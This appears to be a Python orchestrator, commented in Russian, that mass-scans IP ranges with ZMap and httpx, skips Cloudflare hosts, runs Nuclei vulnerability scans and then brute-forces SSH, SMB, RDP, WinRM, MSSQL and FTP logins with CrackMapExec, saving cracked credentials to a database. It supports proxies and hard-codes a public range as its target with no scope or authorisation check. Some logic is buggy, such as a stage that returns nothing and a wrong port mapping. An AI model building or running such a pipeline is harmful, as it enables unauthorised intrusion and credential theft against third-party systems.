#!/usr/bin/env python3
"""
Асинхронный оркестратор сканирования
ZMap → httpx → CF Filter → zgrab2 → Nuclei → Hydra
"""

import asyncio
import json
import ipaddress
import aiofiles
import aiohttp
from pathlib import Path
from datetime import datetime
from typing import List, Dict, Optional
from dataclasses import dataclass, asdict
from collections import defaultdict
import logging

# Database & Queue
import redis
import psycopg2
from psycopg2.extras import execute_values

# ===== CONFIG =====
@dataclass
class Config:
    # Paths
    base_dir: Path = Path("/home/argentum/scanner")
    output_dir: Path = base_dir / "output"
    tools_dir: Path = Path("/usr/local/bin")
    
    # Tools
    zmap: str = "/usr/sbin/zmap"
    httpx: str = str(tools_dir / "httpx")
    zgrab2: str = str(tools_dir / "zgrab2")
    nuclei: str = str(tools_dir / "nuclei")
    crackmapexec: str = "/usr/bin/crackmapexec"  # CrackMapExec path
    
    # Scan params
    ports: List[str] = None
    zmap_rate: int = 10000
    httpx_threads: int = 100
    timeout: int = 5
    
    # Proxy support
    proxy_http: Optional[str] = None  # http://user:pass@host:port
    proxy_socks5: Optional[str] = None  # socks5://host:port
    
    # Brute-force
    brute_users: Path = base_dir / "wordlists" / "users.txt"
    brute_passwords: Path = base_dir / "wordlists" / "passwords.txt"
    brute_timeout: int = 10
    
    # Database
    redis_url: str = "redis://localhost:6379/0"
    postgres_dsn: str = "postgresql://scanner:scanner@localhost/scanner"
    
    # Cloudflare ranges
    cf_ranges: List[str] = None

    def __post_init__(self):
        if self.ports is None:
            self.ports = ["80", "443", "8080", "8443"]
        if self.cf_ranges is None:
            self.cf_ranges = [
                "103.21.244.0/22", "103.22.200.0/22", "104.16.0.0/13",
                "104.24.0.0/14", "172.64.0.0/13", "131.0.72.0/22",
            ]

# ===== LOGGING =====
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(name)s: %(message)s',
    handlers=[
        logging.FileHandler(str(Path(__file__).parent / 'logs' / 'scanner.log')),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger('orchestrator')

# ===== DATABASE =====
class Database:
    def __init__(self, config: Config):
        self.redis = redis.from_url(config.redis_url, decode_responses=True)
        self.pg_dsn = config.postgres_dsn
        self._init_postgres()
    
    def _init_postgres(self):
        """Создание таблиц"""
        with psycopg2.connect(self.pg_dsn) as conn:
            with conn.cursor() as cur:
                cur.execute("""
                    CREATE TABLE IF NOT EXISTS scans (
                        id SERIAL PRIMARY KEY,
                        target TEXT NOT NULL,
                        status TEXT DEFAULT 'pending',
                        started_at TIMESTAMP DEFAULT NOW(),
                        finished_at TIMESTAMP,
                        stats JSONB DEFAULT '{}'
                    );
                    
                    CREATE TABLE IF NOT EXISTS results (
                        id SERIAL PRIMARY KEY,
                        scan_id INTEGER REFERENCES scans(id),
                        ip TEXT NOT NULL,
                        port INTEGER,
                        stage TEXT,
                        data JSONB,
                        severity TEXT,
                        created_at TIMESTAMP DEFAULT NOW()
                    );
                    
                    CREATE INDEX IF NOT EXISTS idx_results_scan ON results(scan_id);
                    CREATE INDEX IF NOT EXISTS idx_results_severity ON results(severity);
                """)
                conn.commit()
    
    def create_scan(self, target: str) -> int:
        """Создание новой задачи сканирования"""
        with psycopg2.connect(self.pg_dsn) as conn:
            with conn.cursor() as cur:
                cur.execute(
                    "INSERT INTO scans (target, status) VALUES (%s, %s) RETURNING id",
                    (target, 'running')
                )
                scan_id = cur.fetchone()[0]
                conn.commit()
                return scan_id
    
    def update_scan_status(self, scan_id: int, status: str, stats: dict = None):
        """Обновление статуса сканирования"""
        with psycopg2.connect(self.pg_dsn) as conn:
            with conn.cursor() as cur:
                if status == 'completed':
                    cur.execute(
                        """UPDATE scans 
                        SET status = %s, finished_at = NOW(), stats = %s 
                        WHERE id = %s""",
                        (status, json.dumps(stats or {}), scan_id)
                    )
                else:
                    cur.execute(
                        "UPDATE scans SET status = %s WHERE id = %s",
                        (status, scan_id)
                    )
                conn.commit()
    
    def save_results(self, scan_id: int, results: List[Dict]):
        """Batch сохранение результатов"""
        if not results:
            return
        
        with psycopg2.connect(self.pg_dsn) as conn:
            with conn.cursor() as cur:
                values = [
                    (
                        scan_id,
                        r.get('ip'),
                        r.get('port'),
                        r.get('stage'),
                        json.dumps(r.get('data', {})),
                        r.get('severity', 'info')
                    )
                    for r in results
                ]
                execute_values(
                    cur,
                    """INSERT INTO results 
                    (scan_id, ip, port, stage, data, severity) 
                    VALUES %s""",
                    values
                )
                conn.commit()
    
    def get_scan_stats(self, scan_id: int) -> dict:
        """Получение статистики сканирования"""
        with psycopg2.connect(self.pg_dsn) as conn:
            with conn.cursor() as cur:
                cur.execute("""
                    SELECT 
                        COUNT(*) as total,
                        COUNT(*) FILTER (WHERE severity = 'critical') as critical,
                        COUNT(*) FILTER (WHERE severity = 'high') as high,
                        COUNT(*) FILTER (WHERE severity = 'medium') as medium,
                        COUNT(*) FILTER (WHERE stage = 'nuclei') as nuclei_hits,
                        COUNT(*) FILTER (WHERE stage = 'brute') as brute_success
                    FROM results WHERE scan_id = %s""",
                    (scan_id,)
                )
                row = cur.fetchone()
                return {
                    'total': row[0],
                    'critical': row[1],
                    'high': row[2],
                    'medium': row[3],
                    'nuclei': row[4],
                    'brute': row[5]
                }

# ===== UTILS =====
def is_cf_ip(ip_str: str, cf_ranges: List[str]) -> bool:
    """Проверка IP на принадлежность Cloudflare"""
    try:
        ip = ipaddress.ip_address(ip_str)
        return any(ip in ipaddress.ip_network(r) for r in cf_ranges)
    except ValueError:
        return False

async def run_cmd(cmd: List[str], stdin: str = None, proxy: str = None) -> tuple:
    """Асинхронный запуск команды"""
    logger.info(f"Running: {' '.join(cmd)}")
    
    env = None
    if proxy:
        env = {
            'http_proxy': proxy,
            'https_proxy': proxy,
            'HTTP_PROXY': proxy,
            'HTTPS_PROXY': proxy
        }
    
    proc = await asyncio.create_subprocess_exec(
        *cmd,
        stdin=asyncio.subprocess.PIPE if stdin else None,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.PIPE,
        env=env
    )
    
    stdout, stderr = await proc.communicate(
        input=stdin.encode() if stdin else None
    )
    
    return stdout.decode(), stderr.decode(), proc.returncode

# ===== SCANNING STAGES =====
class Scanner:
    def __init__(self, config: Config, db: Database):
        self.config = config
        self.db = db
        self.stats = defaultdict(int)
    
    async def stage_zmap(self, target: str, scan_id: int) -> List[str]:
        """ZMap сканирование"""
        logger.info(f"[{scan_id}] ZMap scanning {target}")
        
        try:
            ip = ipaddress.ip_address(target)
            logger.info(f"[{scan_id}] Single IP detected, skipping ZMap")
            self.db.redis.publish('scan_updates', json.dumps({
                'scan_id': scan_id,
                'stage': 'zmap',
                'count': 1
            }))
            return [str(ip)]
        except ValueError:
            pass
        
        output_file = self.config.output_dir / f"scan_{scan_id}" / "zmap.txt"
        output_file.parent.mkdir(parents=True, exist_ok=True)
        
        all_ips = set()
        
        for port in self.config.ports:
            cmd = [
                'sudo', self.config.zmap,
                '-p', port,
                '-r', str(self.config.zmap_rate),
                '-B', '10M',
                '-o', str(output_file),
                target
            ]
            
            await run_cmd(cmd)
            
            if output_file.exists():
                async with aiofiles.open(output_file) as f:
                    async for line in f:
                        ip = line.strip()
                        if ip:
                            all_ips.add(ip)
        
        ips = list(all_ips)
        self.stats['zmap_found'] = len(ips)
        logger.info(f"[{scan_id}] ZMap found: {len(ips)} hosts")
        
        self.db.redis.publish('scan_updates', json.dumps({
            'scan_id': scan_id,
            'stage': 'zmap',
            'count': len(ips)
        }))
        
        return ips
    
    async def stage_httpx(self, ips: List[str], scan_id: int) -> List[Dict]:
        """HTTP проверка с httpx"""
        logger.info(f"[{scan_id}] httpx probing {len(ips)} hosts")
        
        input_file = self.config.output_dir / f"scan_{scan_id}" / "httpx_input.txt"
        
        async with aiofiles.open(input_file, 'w') as f:
            await f.write('\n'.join(ips))
        
        cmd = [
            self.config.httpx,
            '-l', str(input_file),
            '-ports', ','.join(self.config.ports),
            '-json',
            '-silent',
            '-threads', str(self.config.httpx_threads),
            '-timeout', str(self.config.timeout),
            '-status-code',
            '-tech-detect',
            '-title',
            '-server',
            '-follow-redirects'
        ]
        
        proxy = self.config.proxy_http or self.config.proxy_socks5
        if proxy:
            cmd.extend(['-http-proxy', proxy])
        
        stdout, _, _ = await run_cmd(cmd, proxy=proxy)
        
        results = []
        for line in stdout.splitlines():
            if not line.strip():
                continue
            try:
                data = json.loads(line)
                if not data.get('failed'):
                    results.append(data)
            except json.JSONDecodeError:
                pass
        
        self.stats['httpx_alive'] = len(results)
        logger.info(f"[{scan_id}] httpx alive: {len(results)}")
        
        self.db.redis.publish('scan_updates', json.dumps({
            'scan_id': scan_id,
            'stage': 'httpx',
            'count': len(results)
        }))
        
        return results
    
    async def stage_filter_cf(self, results: List[Dict], scan_id: int) -> List[Dict]:
        """Фильтрация Cloudflare"""
        filtered = []
        cf_count = 0
        
        for entry in results:
            ip = entry.get('host_ip') or entry.get('ip') or entry.get('input', '').split(':')[0]
            
            if not ip:
                continue
            
            if is_cf_ip(ip, self.config.cf_ranges):
                cf_count += 1
                continue
            
            entry['_ip'] = ip
            filtered.append(entry)
        
        self.stats['filtered'] = len(filtered)
        self.stats['cf_filtered'] = cf_count
        
        logger.info(f"[{scan_id}] Filtered: {len(filtered)} (removed {cf_count} CF)")
        
        self.db.redis.publish('scan_updates', json.dumps({
            'scan_id': scan_id,
            'stage': 'cf_filter',
            'count': len(filtered)
        }))
        
        return filtered
    
    # === ИСПРАВЛЕННЫЙ МЕТОД ===
    async def stage_zgrab2(self, httpx_results: List[Dict], scan_id: int) -> List[Dict]:
        if not httpx_results:
            return []

        # Группируем по порту
        targets_by_port = defaultdict(list)
        for entry in httpx_results:
            url = entry.get('url', '')
            port = entry.get('port')
            ip = entry.get('_ip') or entry.get('host_ip')

            if url.startswith('https://') and ip and port in (443, 8443):
                targets_by_port[port].append(ip)

        if not targets_by_port:
            logger.info(f"[{scan_id}] No valid HTTPS targets for zgrab2")
            return []

        all_records = []
        for port, ips in targets_by_port.items():
            input_file = self.config.output_dir / f"scan_{scan_id}" / f"zgrab_input_{port}.txt"
            async with aiofiles.open(input_file, 'w') as f:
                await f.write('\n'.join(ips))

            cmd = [
                self.config.zgrab2, 'tls',
                '--blocklist-file', '/dev/null',
                '--input-file', str(input_file),
                '--port', str(port),
                '--connect-timeout', f"{self.config.timeout}s",
                '--target-timeout', f"{self.config.timeout * 3}s",
                '--senders', '30'
            ]

            stdout, _, _ = await run_cmd(cmd)

            records = []
            for line in stdout.splitlines():
                if line.strip():
                    try:
                        records.append(json.loads(line))
                    except json.JSONDecodeError:
                        pass

            all_records.extend(records)
            self.stats['zgrab_tls'] += len(records)

        logger.info(f"[{scan_id}] zgrab2: {len(all_records)} TLS records")
        self.db.redis.publish('scan_updates', json.dumps({
            'scan_id': scan_id,
            'stage': 'zgrab2',
            'count': len(all_records)
        }))

    async def stage_nuclei(self, targets: List[str], scan_id: int) -> List[Dict]:
        """Nuclei vulnerability scanning"""
        if not targets:
            return []
        
        logger.info(f"[{scan_id}] Nuclei scanning {len(targets)} targets")
        
        input_file = self.config.output_dir / f"scan_{scan_id}" / "nuclei_input.txt"
        output_file = self.config.output_dir / f"scan_{scan_id}" / "nuclei_output.json"
        
        async with aiofiles.open(input_file, 'w') as f:
            await f.write('\n'.join(targets))
        
        cmd = [
            self.config.nuclei,
            '-l', str(input_file),
            '-json',
            '-o', str(output_file),
            '-severity', 'critical,high,medium',
            '-c', '50',
            '-rate-limit', '150',
            '-silent'
        ]
        
        proxy = self.config.proxy_http or self.config.proxy_socks5
        if proxy:
            cmd.extend(['-proxy', proxy])
        
        await run_cmd(cmd, proxy=proxy)
        
        results = []
        if output_file.exists():
            async with aiofiles.open(output_file) as f:
                async for line in f:
                    try:
                        results.append(json.loads(line))
                    except json.JSONDecodeError:
                        pass
        
        self.stats['nuclei_found'] = len(results)
        logger.info(f"[{scan_id}] Nuclei found: {len(results)} vulnerabilities")
        
        db_results = [
            {
                'ip': r.get('host', '').split('://')[1].split(':')[0] if '://' in r.get('host', '') else r.get('host'),
                'port': 443,
                'stage': 'nuclei',
                'severity': r.get('info', {}).get('severity', 'info'),
                'data': {
                    'template': r.get('template-id'),
                    'name': r.get('info', {}).get('name'),
                    'matcher': r.get('matcher-name'),
                    'curl': r.get('curl-command')
                }
            }
            for r in results
        ]
        
        self.db.save_results(scan_id, db_results)
        
        self.db.redis.publish('scan_updates', json.dumps({
            'scan_id': scan_id,
            'stage': 'nuclei',
            'count': len(results)
        }))
        
        return results
    
    async def stage_brute(self, targets: List[Dict], scan_id: int) -> List[Dict]:
        """Brute-force with CrackMapExec"""
        if not targets:
            return []
        
        logger.info(f"[{scan_id}] Starting CrackMapExec brute-force on {len(targets)} targets")
        
        results = []
        protocols = {
            '22': 'ssh',
            '445': 'smb',
            '3389': 'rdp',
            '3389': 'rdp',
            '3306': 'mssql',
            '5985': 'winrm',
            '1433': 'mssql',
            '5432': 'postgres',
            '21': 'ftp',
        }
        
        by_protocol = defaultdict(list)
        for target in targets:
            ip = target.get('_ip')
            port = str(target.get('port', 22))
            protocol = protocols.get(port)
            
            if protocol and ip:
                by_protocol[protocol].append(ip)
        
        tasks = []
        for protocol, ips in by_protocol.items():
            if not ips:
                continue
            
            targets_file = self.config.output_dir / f"scan_{scan_id}" / f"cme_{protocol}_targets.txt"
            targets_file.parent.mkdir(parents=True, exist_ok=True)
            
            async with aiofiles.open(targets_file, 'w') as f:
                await f.write('\n'.join(ips))
            
            tasks.append(self._brute_cme(protocol, targets_file, scan_id))
        
        results_nested = await asyncio.gather(*tasks, return_exceptions=True)
        
        for result_list in results_nested:
            if result_list and not isinstance(result_list, Exception):
                results.extend(result_list)
        
        self.stats['brute_success'] = len(results)
        logger.info(f"[{scan_id}] CrackMapExec success: {len(results)}")
        
        db_results = [
            {
                'ip': r['ip'],
                'port': r['port'],
                'stage': 'brute',
                'severity': 'critical',
                'data': {
                    'protocol': r['protocol'],
                    'username': r['username'],
                    'password': r['password'],
                    'tool': 'crackmapexec'
                }
            }
            for r in results
        ]
        
        self.db.save_results(scan_id, db_results)
        
        self.db.redis.publish('scan_updates', json.dumps({
            'scan_id': scan_id,
            'stage': 'brute',
            'count': len(results)
        }))
        
        return results
    
    async def _brute_cme(self, protocol: str, targets_file: Path, scan_id: int) -> List[Dict]:
        """NetExec/CrackMapExec brute-force for specific protocol"""
        output_file = self.config.output_dir / f"scan_{scan_id}" / f"cme_{protocol}_results.txt"
        
        # Detect if using NetExec or CrackMapExec
        tool_name = 'netexec' if 'netexec' in self.config.crackmapexec else 'crackmapexec'
        
        # NetExec/CrackMapExec command
        cmd = [
            self.config.crackmapexec,
            protocol,
            str(targets_file),
            '-u', str(self.config.brute_users),
            '-p', str(self.config.brute_passwords),
            '-t', '10',  # threads
            '--continue-on-success'
        ]
        
        # Add protocol-specific options
        if protocol == 'smb':
            cmd.extend(['--shares'])
        elif protocol == 'ssh':
            cmd.extend(['--timeout', str(self.config.brute_timeout)])
        
        logger.info(f"Running {tool_name} {protocol} on {targets_file}")
        
        stdout, stderr, rc = await run_cmd(cmd)
        
        # Parse results
        results = []
        output = stdout + stderr
        
        # NetExec output patterns:
        # SMB  192.168.1.1  445  WORKGROUP  [+] admin:password123
        # SSH  10.10.10.10  22             [+] root:toor
        
        for line in output.splitlines():
            line = line.strip()
            
            # Look for success markers
            if '[+]' not in line:
                continue
            
            try:
                # Split by whitespace
                parts = [p for p in line.split() if p]
                
                # Find protocol, IP, and credentials
                protocol_idx = 0
                ip = None
                port = None
                creds = None
                
                for i, part in enumerate(parts):
                    # Protocol is first
                    if i == 0:
                        protocol_name = part.upper()
                    
                    # IP address pattern
                    elif '.' in part and part.replace('.', '').isdigit():
                        ip = part
                        # Port is usually next
                        if i + 1 < len(parts) and parts[i + 1].isdigit():
                            port = parts[i + 1]
                    
                    # Credentials pattern: [+] username:password
                    elif '[+]' in part:
                        # Next element should be credentials
                        if i + 1 < len(parts) and ':' in parts[i + 1]:
                            creds = parts[i + 1]
                            break
                
                if ip and creds and ':' in creds:
                    username, password = creds.split(':', 1)
                    
                    # Default ports if not found
                    if not port:
                        port_map = {
                            'SMB': '445',
                            'SSH': '22',
                            'RDP': '3389',
                            'WINRM': '5985',
                            'MSSQL': '1433',
                            'FTP': '21'
                        }
                        port = port_map.get(protocol_name, '22')
                    
                    results.append({
                        'ip': ip,
                        'port': port,
                        'protocol': protocol,
                        'username': username,
                        'password': password
                    })
                    
                    logger.info(f"[{scan_id}] Success: {ip}:{port} {username}:{password}")
                    
            except Exception as e:
                logger.warning(f"Failed to parse line: {line} - {e}")
                continue
        
        # Also parse output file if exists
        if output_file.exists():
            async with aiofiles.open(output_file) as f:
                async for line in f:
                    if 'Pwn3d!' in line or 'STATUS_SUCCESS' in line:
                        logger.info(f"Additional success indicator: {line.strip()}")
        
        return results
    
    async def scan(self, target: str) -> Dict:
        """Полный цикл сканирования"""
        scan_id = self.db.create_scan(target)
        
        try:
            # 1. ZMap
            ips = await self.stage_zmap(target, scan_id)
            if not ips:
                raise ValueError("No IPs found")
            
            # 2. httpx
            httpx_results = await self.stage_httpx(ips, scan_id)
            if not httpx_results:
                raise ValueError("No HTTP responses")
            
            # 3. CF Filter
            filtered = await self.stage_filter_cf(httpx_results, scan_id)
            if not filtered:
                logger.warning(f"[{scan_id}] All IPs are Cloudflare")
                filtered = httpx_results  # продолжаем со всеми
            
            # 4. zgrab2 — ПЕРЕДАЁМ httpx_results, а не IP!
            tls_results = await self.stage_zgrab2(filtered, scan_id)
            
            # 5. Nuclei
            targets = [entry['url'] for entry in filtered if 'url' in entry and entry['url'].startswith(('http://', 'https://'))]
            nuclei_results = await self.stage_nuclei(targets, scan_id)
            
            # 6. Brute-force (только если Nuclei не нашёл critical уязвимости)
            critical_found = any(
                r.get('info', {}).get('severity') == 'critical' 
                for r in nuclei_results
            )
            
            if not critical_found:
                logger.info(f"[{scan_id}] No critical vulns, starting brute-force")
                await self.stage_brute(filtered, scan_id)
            else:
                logger.info(f"[{scan_id}] Critical vulns found, skipping brute-force")
            
            # Финализация
            stats = dict(self.stats)
            self.db.update_scan_status(scan_id, 'completed', stats)
            
            logger.info(f"[{scan_id}] Scan completed: {stats}")
            
            return {
                'scan_id': scan_id,
                'status': 'completed',
                'stats': stats
            }
            
        except Exception as e:
            logger.error(f"[{scan_id}] Scan failed: {e}")
            self.db.update_scan_status(scan_id, 'failed')
            raise

# ===== MAIN =====
async def main():
    config = Config()
    
    # Создание директорий
    config.output_dir.mkdir(parents=True, exist_ok=True)
    config.base_dir.joinpath('wordlists').mkdir(exist_ok=True)
    
    # Инициализация БД
    db = Database(config)
    
    # Создание сканера
    scanner = Scanner(config, db)
    
    # Пример: сканирование диапазона
    target = "103.20.234.0/23"
    
    result = await scanner.scan(target)
    print(json.dumps(result, indent=2))

if __name__ == "__main__":
    asyncio.run(main())